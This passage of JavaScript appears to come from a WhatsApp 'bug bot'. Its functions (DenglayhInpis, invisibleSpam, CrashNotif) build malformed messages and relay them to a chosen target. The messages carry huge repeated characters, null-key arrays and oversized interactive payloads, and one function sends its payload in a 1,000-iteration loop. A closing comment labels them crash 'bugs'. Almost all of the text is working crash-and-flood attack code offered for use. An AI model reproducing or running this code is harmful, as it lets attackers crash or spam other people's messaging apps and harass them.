    fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
    fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
    mediaKeyTimestamp: "1775044724",
              stickerSentTs: "1775044724091"
            }
          }
        }
      }
    }

    await sock.relayMessage(target, message, {
      messageId: sock.generateMessageTag()
    })

    console.log("Succes Sent")
  } catch (err) {
    console.error("Error:", err)
  }
 }
}
*/
async function DenglayhInpis(sock, target) {
  for (let i = 0; i < 1000; i++) {
    await sock.relayMessage(
      "status@broadcast",
      {
        imageMessage: {
          url: "https://mmg.whatsapp.net/o1/v/t24/f2/m269/AQN5SPRzLJC6O-BbxyC5MdKx4_dnGVbIx1YkCz7vUM_I4lZaqXevb8TxmFJPT0mbUhEuVm8GQzv0i1e6Lw4kX8hG-x21PraPl0Xb6bAVhA?ccb=9-4&oh=01_Q5Aa1wH8yrMTOlemKf-tfJL-qKzHP83DzTL4M0oOd0OA3gwMlg&oe=68723029&_nc_sid=e6ed6c&mms3=true",
          mimetype: "image/jpeg",
          fileSha256: "UFo9Q2lDI3u2ttTEIZUgR21/cKk2g1MRkh4w5Ctks7U=",
          fileLength: "98",
          height: 4,
          width: 4,
          mediaKey: "UBWMsBkh2YZ4V1m+yFzsXcojeEt3xf26Ml5SBjwaJVY=",
          fileEncSha256: "9mEyFfxHmkZltimvnQqJK/62Jt3eTRAdY1GUPsvAnpE=",
          directPath: "/o1/v/t24/f2/m269/AQN5SPRzLJC6O-BbxyC5MdKx4_dnGVbIx1YkCz7vUM_I4lZaqXevb8TxmFJPT0mbUhEuVm8GQzv0i1e6Lw4kX8hG-x21PraPl0Xb6bAVhA?ccb=9-4&oh=01_Q5Aa1wH8yrMTOlemKf-tfJL-qKzHP83DzTL4M0oOd0OA3gwMlg&oe=68723029&_nc_sid=e6ed6c",
          mediaKeyTimestamp: "1749728782"
        },
        hasMediaAttachment: true,
        nativeFlowMessage: {
          messageParamsJson: ""
        },
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2
        },
        interactiveResponseMessage: {
          body: {
            text: "",
            format: "DEFAULT"
          },
          nativeFlowResponseMessage: {
            name: "call_permission_request",
            paramsJson: "}".repeat(100000),
            version: 3
          },
          contextInfo: {
            remoteJid: "K",
            urlTrackingMap: {
              urlTrackingMapElements: Array.from({ length: 4000 }, () => ({
                "\u0000": "\u0000"
              }))
            }
          }
        }
      },
      {
        statusJidList: [target],
        additionalNodes: [
          {
            tag: "meta",
            attrs: { status_setting: "contacts" },
            content: [
              {
                tag: "mentioned_users",
                attrs: {},
                content: [
                  {
                    tag: "to",
                    attrs: { jid: target },
                    content: []
                  }
                ]
              }
            ]
          }
        ]
      }
    );
  }
}

async function invisibleSpam(target) {
    const type = ["galaxy_message", "call_permission_request", "address_message", "payment_method", "mpm"];
    
    for (const x of type) {
        const enty = Math.floor(Math.random() * type.length);
        const msg = generateWAMessageFromContent(
            target,
            {
                viewOnceMessage: {
                    message: {
                        interactiveResponseMessage: {
                            body: {
                                text: "\u0003",
                                format: "DEFAULT"
                            },
                            nativeFlowResponseMessage: {
                                name: x,
                                paramsJson: "\x10".repeat(1000000),
                                version: 3
                            },
                            entryPointConversionSource: type[enty]
                        }
                    }
                }
            },
            {
                participant: { jid: target }
            }
        );
        
        await sock.relayMessage(
            target,
            {
                groupStatusMessageV2: {
                    message: msg.message
                }
            },
            {
                messageId: msg.key.id,
                participant: { jid: target }
            }
        );
        
        await new Promise(resolve => setTimeout(resolve, 1000));
    }
}
async function CrashNotif(sock, target) {
  try {
    let msg = {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            header: {
              title: "F1" + "꧀".repeat(30000) + "ꦽ".repeat(30000),
              subtitle: "Redbull" + "꧀".repeat(40000) + "ꦽ".repeat(30000),
              hasMediaAttachment: false
            },
            body: {
              text: "Hello"
            },
            footer: {
              text: "#-F1Ravcer¿?"
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "cta_url",
                  buttonParamsJson: JSON.stringify({
                    display_text: "ꦽ".repeat(30000),
                    url: "https://t.me/blackmambaforyou"
                  })
                },
                {
                  name: "quick_reply",
                  buttonParamsJson: JSON.stringify({
                    display_text: "ꦽ".repeat(30000),
                    id: "btn_1"
                  })
                }
              ]
            },
            contextInfo: {
              stanzaId: "ABC123",
               participant: "628xxxx@s.whatsapp.net",
               remoteJid: "status@broadcast",
               quotedMessage: {
               conversation: "X"
            },
            mentionedJid: [
              "628xxxx@s.whatsapp.net"
            ],
              forwardingScore: 1,
              isForwarded: false,
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            }
          }
        }
      }
    };

    await sock.relayMessage(target, msg, {
      messageId: generateMessageID()
    });

  } catch (err) {
    console.error("X Error:", err);
  }
}
// ~ End Function Bugs